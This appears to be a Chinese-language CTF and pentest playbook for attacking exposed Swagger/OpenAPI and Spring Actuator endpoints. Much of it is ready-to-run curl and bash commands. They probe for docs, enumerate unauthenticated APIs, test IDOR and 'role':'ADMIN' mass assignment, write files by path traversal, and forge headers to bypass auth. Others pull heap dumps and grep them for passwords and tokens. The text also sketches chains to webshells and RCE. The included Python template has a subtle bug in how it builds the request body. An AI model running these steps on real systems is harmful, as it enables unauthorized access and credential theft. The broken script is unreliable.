---
title: Swagger/OpenAPI 文档暴露与未授权接口利用
categories: ["web"]
topics: ["swagger-ui 探测", "api-docs 枚举", "springfox 与 springdoc 差异", "knife4j 信息泄露", "未授权接口到 RCE"]
signals: ["swagger-ui", "v2/api-docs", "v3/api-docs", "openapi.json", "knife4j"]
load_when: 目标是 Java/Spring、Go(swag)、Node 后端，怀疑存在 Swagger 文档暴露、未授权接口或调试端点
---

# Swagger/OpenAPI 文档暴露与未授权接口利用

> **适用版本**：springfox-swagger2 2.9.x、springdoc-openapi 1.6–2.6、knife4j 2.x–4.x、swaggo/swag 1.8.x、FastAPI 0.90+、NestJS @nestjs/swagger 4–7（差异处已标注）
> **最后更新**：2026-12-06
> **覆盖**：文档端点探测 → spec 解析与接口枚举 → 隐藏参数/调试端点 → springfox vs springdoc 差异 → 越权与 RCE 链路 → knife4j 额外泄露
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：访问 `/swagger-ui/index.html` 或 `/swagger-ui.html` 出现 Swagger UI 页面（标题、Try it out 按钮），且同源可拉到 `/v2/api-docs`（springfox）或 `/v3/api-docs`（springdoc）JSON。

5 分钟命令清单（bash）：

```bash
T=http://TARGET
for p in /swagger-ui.html /swagger-ui/index.html /swagger-ui/ \
         /v2/api-docs /v3/api-docs /v3/api-docs/swagger-config \
         /openapi.json /openapi.yaml /api-docs /swagger.json \
         /doc.html /swagger-resources /api/swagger.json \
         /v2/api-docs?group=default; do
  printf '%s ' "$(curl -s -o /dev/null -w '%{http_code} %{content_type} %{size_download}' "$T$p")"; echo " $p"
done
```

| 现象 | 推断 |
| --- | --- |
| `/v3/api-docs` 返回 JSON 且含 `"openapi":"3.0.x"` | springdoc（Spring Boot 2.6+ 默认），常配 `/swagger-ui/index.html` |
| `/v2/api-docs` 返回 JSON 且含 `"swagger":"2.0"` | springfox（Spring Boot <2.6 生态多），UI 在 `/swagger-ui.html` |
| `/doc.html` 返回 knife4j 前端页 | 中国区企业常见，另有 `/v3/api-docs/swagger-config` 与增强端点 |
| `/v3/api-docs/swagger-config` 里 `urls` 有多个分组 | 多分组 spec，需按 group 逐个拉，漏组会漏接口 |
| 返回 401/403 但 `/swagger-ui/index.html` 200 | 仅 UI 静态资源放行，spec 被拦截 → 试 UA/Referer 或内部 IP 头伪造 |
| 全部 404，但存在 `/actuator` | Spring Boot Actuator 暴露，转 `/actuator/mappings` 直接枚举路由 |
| 返回 HTML 首页 | 网关/前端 fallback，非真实文档端点，改用字典扫（`/api/v1/...`） |

## 核心知识点

### 端点矩阵与版本对应

Spring 生态三套：① springfox 2.9.2（Spring Boot 2.0–2.5），端点 `/v2/api-docs`、`/swagger-resources`、`/swagger-resources/configuration/ui`、UI 为 `/swagger-ui.html`；启用 `enableUrlTemplating` 时 spec 在 `/v2/api-docs?group=xxx`。② springdoc-openapi 1.x/2.x，端点 `/v3/api-docs`、`/v3/api-docs/swagger-config`、UI 为 `/swagger-ui/index.html`，且支持 `/v3/api-docs.yaml`、`/v3/api-docs/{group}`。③ knife4j（对 springfox 或 springdoc 的增强），UI 在 `/doc.html`，另有 `/v3/api-docs/swagger-config` 与资源 `/webjars/**`，增强接口 `/v2/api-docs-ext`（旧版）会额外返回作者、排序、示例值。非 Java 生态：Go `swaggo` 默认 `/swagger/index.html` + `/swagger/doc.json`；FastAPI 默认 `/docs`、`/redoc`、`/openapi.json`；NestJS 常配 `/api/docs` + `/api-json`；.NET 用 `/swagger/v1/swagger.json`。枚举时按生态字典而非单一列表打，命中率显著提高（已验证）。

### spec 解析与接口枚举

spec 的关键字段：`paths`（路径 → 方法 → `parameters`/`requestBody`/`responses`）、`definitions`（Swagger 2）/`components.schemas`（OAS3）、`securityDefinitions`/`security`（鉴权方式）、`tags`（业务分组）、`servers`/`basePath`（真实前缀）。做法：把 `paths` 全量导出成「方法 + 路径」清单，再按 `security` 分组——**没有 security 定义的接口通常就是不鉴权的**，优先打。注意 `basePath`（v2）或 `servers[0].url`（v3）常是 `/api`，拼 URL 时别漏。`definitions` 里的字段名就是后端 DTO 的真实字段，可用来构造合法 body，包括 `role`、`isAdmin`、`tenantId` 这类用于越权的字段（JSON 绑定若用 `@RequestBody` 强类型会忽略多余字段，但用 `Map` 或配置了 `FAIL_ON_UNKNOWN_PROPERTIES=false` 时可注入）。

### 隐藏参数与调试端点

文档只暴露声明过的接口，真正的宝藏是「文档没写但存在」的：① `parameters` 里 `in: header` 的内部头（`X-Internal-Token`、`X-User-Id`）——很多实现只校验「是否带」而不校验值；② 被 `@ApiIgnore`/`@Hidden` 隐藏的接口仍可通过 `/actuator/mappings` 或 `spring-resources` 拿到；③ 常见调试端点：`/actuator/env`、`/actuator/heapdump`、`/actuator/mappings`、`/actuator/refresh`（配合 eureka 改配置）、`/druid/index.html`（Druid 监控，可看 SQL）、`/h2-console`、`/console`（H2）、`/jolokia`（JMX，可打 logback JNDI）。④ 文档里 `deprecated: true` 的老接口常常还在跑且无鉴权。

### springfox 与 springdoc 差异带来的实际影响

springfox 2.9.2 与 Spring Boot 2.6+ 的 `PathPatternParser` 路径匹配不兼容，会抛 `Failed to start bean 'documentationPluginsBootstrapper'`，因此线上仍在跑的 springfox 站点一定是 Boot ≤2.5；这些站点的 Actuator 端点常全开（`management.endpoints.web.exposure.include=*`），`/actuator/env` 能读到数据库口令。springdoc 在 2.x 后默认关闭 `springdoc.api-docs.enabled` 需显式开，但一旦开，`/v3/api-docs` 默认**不带鉴权**且包含 `servers` 的真实内部地址。行为差异：springfox 的 `@ApiImplicitParam` 会在 spec 里合成参数，springdoc 用 `@Parameter`；解析时两者都能从 spec 读出，无需区分，区别在于分组：springfox 用 `/swagger-resources` 列组，springdoc 用 `/v3/api-docs/swagger-config`。

### 从文档到越权与 RCE 的链路

典型三条链：① **未授权 + IDOR**：spec 显示 `GET /api/user/{id}` 无 security → 遍历 id 拿全量用户（含 admin 的 token/手机号）→ 用拿到的 token 打管理接口。② **参数注入**：spec 暴露 `POST /api/export` 带 `fileName`/`url` 参数 → 路径穿越写文件（`../../../../tmp/shell.jsp`）或 SSRF（导出远程 URL）→ 结合前端上传点落地 webshell。③ **SpEL/表达式**：Spring Cloud Gateway（CVE-2022-22947）或 `/actuator/gateway/routes` 写路由过滤器执行 SpEL；或 `/actuator/env` 改 `logging.config` 指向远程 XML 触发 JNDI（高版本 JDK 需本地 gadget）。CTF 中最常见是 ①+② 的组合：文档给出接口形状，越权拿到 flag 所在的管理接口。RCE 链需实测 JDK 版本（`java.version` 从 `/actuator/info` 或报错页可读）。

### knife4j 的额外信息

knife4j 的 `doc.html` 页面会加载 `/v3/api-docs/swagger-config`，其中 `configUrl`、`urls` 暴露所有分组；旧版（2.x）有 `/v2/api-docs-ext`，返回 `tags` 的 `x-order`、`description`、以及每个接口的**作者与接口说明**（常含内网地址、测试账号、TODO）。knife4j 还带「调试」面板与「全局参数」设置，若后端 CORS 宽松，可在页面上直接发起跨域请求；其 `/webjars/` 资源路径也常被 WAF 放行，可作为绕过路径前缀。另一个细节：knife4j 4.x 的 `doc.html#/home` 会在前端拼 `host`，有时泄露 `http://内网IP:端口`。

## 攻击链与解题流程

### Step 1
**目的**：定位真实存在的文档端点与 spec 分组。
**命令**：
```bash
T=http://TARGET
curl -s "$T/v3/api-docs/swagger-config" | jq .
curl -s "$T/swagger-resources" | jq .
curl -s -o /dev/null -w '%{http_code}\n' "$T/doc.html" "$T/swagger/index.html" "$T/openapi.json"
```
**前提**：目标为 Spring/Go/FastAPI 等常见后端，且未被网关全量拦截。
**失败分支**：全 404 → 用 `/actuator/mappings`（Spring）或从 404 页面栈信息推断框架；被 WAF 拦 → 试 `//v3/api-docs`、`/v3/api-docs/`、`/./v3/api-docs`、`/v3/api-docs%20`、大小写与 `;jsessionid=` 后缀。

### Step 2
**目的**：拉取 spec 并导出接口清单（含鉴权标记）。
**命令**：
```bash
curl -s "$T/v3/api-docs" -o spec.json
jq -r '.paths | to_entries[] | .key as $p | .value | to_entries[] |
  "\(.key|ascii_upcase) \($p)  sec=\(.value.security // "NONE")"' spec.json | sort
jq -r '.components.schemas | keys[]' spec.json 2>/dev/null || jq -r '.definitions | keys[]' spec.json
```
**前提**：spec 可未授权访问。
**失败分支**：spec 401 → 试带 UI 页面的 `Referer`、`X-Requested-With: XMLHttpRequest`、`X-Forwarded-For: 127.0.0.1`；多分组时先读 `swagger-config` 的 `urls` 逐个拉。

### Step 3
**目的**：优先攻击无鉴权接口，确认越权面。
**命令**：
```bash
# 从 Step 2 的清单里挑 sec=NONE 的 GET 先打
curl -s "$T/api/user/1" | jq .
curl -s "$T/api/user/2" | jq .    # IDOR 验证：换 id 是否越权
curl -s -X POST "$T/api/admin/list" -H 'Content-Type: application/json' -d '{}' | head -c 300
```
**前提**：存在标注无 security 的接口，且后端未在网关层统一鉴权。
**失败分支**：全部 401 → 说明鉴权在网关，转去找网关放行规则（静态资源、`/actuator`、`/webjars`）或登录接口拿低权 token 再打；403 → 尝试角色字段注入（`"role":"admin"`）。

### Step 4
**目的**：用 DTO 字段构造合法请求，测试参数注入与越权字段。
**命令**：
```bash
# 用 definitions 里的真实字段名构造 body（示例：UserUpdateDTO）
curl -s -X PUT "$T/api/user/1" -H 'Content-Type: application/json' \
  -d '{"id":1,"username":"u","role":"ADMIN","isAdmin":true,"tenantId":"t1"}'
# 导出类接口测路径穿越/SSRF
curl -s -X POST "$T/api/export" -H 'Content-Type: application/json' \
  -d '{"fileName":"../../../../tmp/poc.txt","url":"http://127.0.0.1:8080/"}'
```
**前提**：spec 的 `definitions` 给出了 DTO 字段；后端用 Map 或宽松反序列化。
**失败分支**：字段被忽略 → 换 `@JsonProperty` 原名/大小写/下划线写法（`is_admin`）；穿越被拦 → 试 `..%2f`、`....//`、`..%252f`、绝对路径 `/tmp/poc.txt`。

### Step 5
**目的**：串成完整链（读配置 → 提权 → RCE 或直接读 flag）。
**命令**：
```bash
curl -s "$T/actuator/env" | jq -r '.propertySources[].properties | keys[]' | head -40
curl -s "$T/actuator/heapdump" -o heap.bin && strings heap.bin | grep -iE 'password|secret|token' | head
curl -s "$T/actuator/mappings" | jq -r '..|.predicate?//empty' | head -30
```
**前提**：Actuator 暴露（springfox 老站高概率）；或已有管理员权限。
**失败分支**：Actuator 404 → 试 `/actuator`、`/manage/actuator`、`/actuator/health` 探存活后逐端点打；heapdump 太大 → 用 MAT 或 `strings | grep` 定向。

## 常见变体与绕过

- **路径前缀变体**：`/api/v3/api-docs`、`/gateway/v3/api-docs`、`/prod-api/v3/api-docs`（若依框架典型前缀 `prod-api`）、`/xxx/v2/api-docs`。先确认网关 stripped prefix。
- **YAML 端点**：springdoc 支持 `/v3/api-docs.yaml`，有些网关只拦 `.json`；knife4j 支持 `/v3/api-docs/swagger-config` 直接读。
- **UI 存在但 spec 拦截**：UI 是静态资源走 `ResourceHttpRequestHandler`，spec 是 Controller 走拦截器。绕过思路：从 UI 页面里的 `url` 参数读出 spec 路径；或用 `/swagger-ui/index.html?url=/v3/api-docs` 让前端代理；或找 `/v3/api-docs/**` 在 `WebMvcConfigurer` 里被放行但大小写不同（`/V3/api-docs`）。
- **分组爆破**：`swagger-config` 的 `urls` 只列注册组；有些组由 `GroupedOpenApi` 动态生成，可试 `/v3/api-docs/admin`、`/v3/api-docs/internal`、`/v3/api-docs/all`。
- **若依（RuoYi）系列**：`/prod-api/v3/api-docs`、`/prod-api/swagger-ui/index.html`，且默认口令 `admin/admin123`；未授权接口 `/prod-api/tool/gen/createTable`（历史上可 SQL 注入/建表）。
- **FastAPI**：`/docs`、`/redoc` 常在，`/openapi.json` 给出所有 `operationId`；调试模式 `debug=True` 时异常页回显栈与源码行。
- **Go swaggo**：`/swagger/doc.json`；若用 `gin-swagger`，`/swagger/*any` 与静态资源同源放行。
- **NestJS**：`SwaggerModule.setup('docs', app, doc)` 的路径可任意，常见 `/docs`、`/api`；`/api-json` 是 JSON。
- **CORS 放大**：spec 端点常配 `Access-Control-Allow-Origin: *`，可在恶意页面直接读取内网文档（配合 DNS rebinding）。
- **错误页回显**：非法 JSON 打到 Spring 会返回 `HttpMessageNotReadableException` 栈，含类名与字段，可反推 DTO。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 安装 |
| --- | --- | --- | --- |
| curl + jq | jq ≥1.6 | 探测与 spec 解析 | 系统自带 / `apt install jq` |
| ffuf | 2.1.x | 端点字典爆破 | `go install github.com/ffuf/ffuf/v2@latest` |
| kiterunner | 0.1.x | API 路由爆破（带 wordlist） | GitHub 发行版 |
| swagger-ui 解析 | — | 直接浏览器打开 UI 点 Try it out | 内置 |
| nuclei | 3.x | 模板化探测 swagger 暴露 | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |
| Arjun | 2.2.x | 隐藏参数发现 | `pip install arjun` |

### 模板一：端点探测 + 分组枚举

```bash
#!/usr/bin/env bash
# 用法: ./swag.sh http://target
set -u
T=${1%/}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
probe(){ printf '%-6s %s\n' "$(curl -s -A "$UA" -o /dev/null -w '%{http_code}' --max-time 8 "$T$1")" "$1"; }
for p in /swagger-ui.html /swagger-ui/index.html /swagger-ui/ /doc.html \
         /v2/api-docs /v2/api-docs-ext /v3/api-docs /v3/api-docs.yaml \
         /v3/api-docs/swagger-config /swagger-resources /swagger.json \
         /openapi.json /openapi.yaml /api-docs /swagger/doc.json \
         /swagger/v1/swagger.json /api-json /docs /redoc \
         /prod-api/v3/api-docs /prod-api/swagger-ui/index.html \
         /actuator /actuator/env /actuator/mappings /actuator/heapdump; do
  probe "$p"
done
# 分组枚举
curl -s -A "$UA" "$T/v3/api-docs/swagger-config" 2>/dev/null \
 | jq -r '.urls[]?.url' 2>/dev/null \
 | while read -r u; do echo "GROUP $u"; curl -s -A "$UA" "$T$u" -o "spec_$(basename "$u").json"; done
```

### 模板二：spec → 无鉴权接口清单（Markdown）

```python
#!/usr/bin/env python3
# 用法: python3 speclist.py spec.json  -> 打印按鉴权分组的接口表
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
base = d.get("basePath", "")
srv = d.get("servers") or []
host = (srv[0].get("url", "") if srv else "") or base
glob_sec = d.get("security")
rows = []
for path, item in (d.get("paths") or {}).items():
    for m, op in item.items():
        if m not in ("get", "post", "put", "delete", "patch", "head", "options"):
            continue
        sec = op.get("security", glob_sec)
        tag = "NONE" if sec in (None, [], {}) else "AUTH"
        prm = []
        for p in op.get("parameters", []) or []:
            prm.append(f'{p.get("name")}({p.get("in")})')
        body = "$ref:" + op.get("requestBody", {}).get("content", {})
        rows.append((tag, m.upper(), host.rstrip("/") + path, ",".join(prm), body))
rows.sort()
print("| 鉴权 | 方法 | 路径 | 参数 |")
print("|---|---|---|---|")
for t, m, u, p, _ in rows:
    print(f"| {t} | {m} | `{u}` | {p} |")
print(f"\n共 {len(rows)} 个操作，NONE={sum(1 for r in rows if r[0]=='NONE')}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只打了 `/swagger-ui.html` 就判定无 Swagger | 404 后放弃 | springdoc 的 UI 是 `/swagger-ui/index.html`，两个都要打 |
| 忽略 `basePath`/`servers` | spec 里路径是 `/user/1`，直查 404 | `jq -r '.basePath // .servers[0].url' spec.json` 后拼前缀 |
| 把 spec 的 security 当唯一真相 | 标了 AUTH 的接口实际也不鉴权 | 逐个实测，网关鉴权与代码注解常不一致 |
| 多分组只拉默认组 | 漏掉 admin/internal 组接口 | 先读 `swagger-config` 的 `urls` 列表 |
| 用浏览器直接看 UI 而不导出 spec | 手工点几十个接口效率极低 | 落盘 spec.json 后用模板二生成清单 |
| 认定 401 就无法利用 | 停在 spec 鉴权 | 试 `X-Forwarded-For`、`Referer`、`X-Real-IP`、路径大小写与 `//` |
| 忘了 Actuator 这条旁路 | 只盯文档 | 打 `/actuator/env`、`/actuator/mappings`、`/actuator/heapdump` |
| 误把 200 的 HTML 首页当文档 | 被认为是 SPA fallback | 检查 `content-type` 是否为 `application/json` |

## 进阶方向

- 把 spec 自动转成 sqlmap/nuclei 输入，对每个接口做参数 fuzz（`openapi-to-postman` → `newman` 或 `schemathesis`）。
- 用 `schemathesis` 基于 spec 做属性测试，自动发现 500/未校验字段。
- 关注 Spring Boot Actuator 与 springdoc 的组合打法：`/actuator/env` 改 `springdoc.api-docs.path` 或改数据源。
- 网关侧：Spring Cloud Gateway 的 `/actuator/gateway/routes` 写入 + `AddResponseHeader` SpEL（CVE-2022-22947）需实测版本。
- 对比多环境 spec（dev/test/prod）差异，测试环境常多出 debug 接口与测试账号。
- 把 knife4j 的 `x-order`/`description`/作者信息聚合成社工字典（内网域名、人名拼音做口令）。

## 参考来源

1. springdoc-openapi 官方文档 — https://springdoc.org/（访问于 2026-12-06）
2. springfox 项目仓库 — https://github.com/springfox/springfox（访问于 2026-12-06）
3. OpenAPI Specification 3.0.3 — https://spec.openapis.org/oas/v3.0.3（访问于 2026-12-06）
4. Swagger UI 配置文档 — https://swagger.io/docs/open-source-tools/swagger-ui/usage/configuration/（访问于 2026-12-06）
5. knife4j 官方文档 — https://doc.xiaominfo.com/（访问于 2026-12-06）
6. swaggo/swag 仓库 — https://github.com/swaggo/swag（访问于 2026-12-06）
7. FastAPI 文档：OpenAPI — https://fastapi.tiangolo.com/advanced/extending-openapi/（访问于 2026-12-06）
8. Spring Boot Actuator 端点 — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html（访问于 2026-12-06）
9. OWASP API Security Top 10 — https://owasp.org/API-Security/editions/2023/en/0x11-t10/（访问于 2026-12-06）
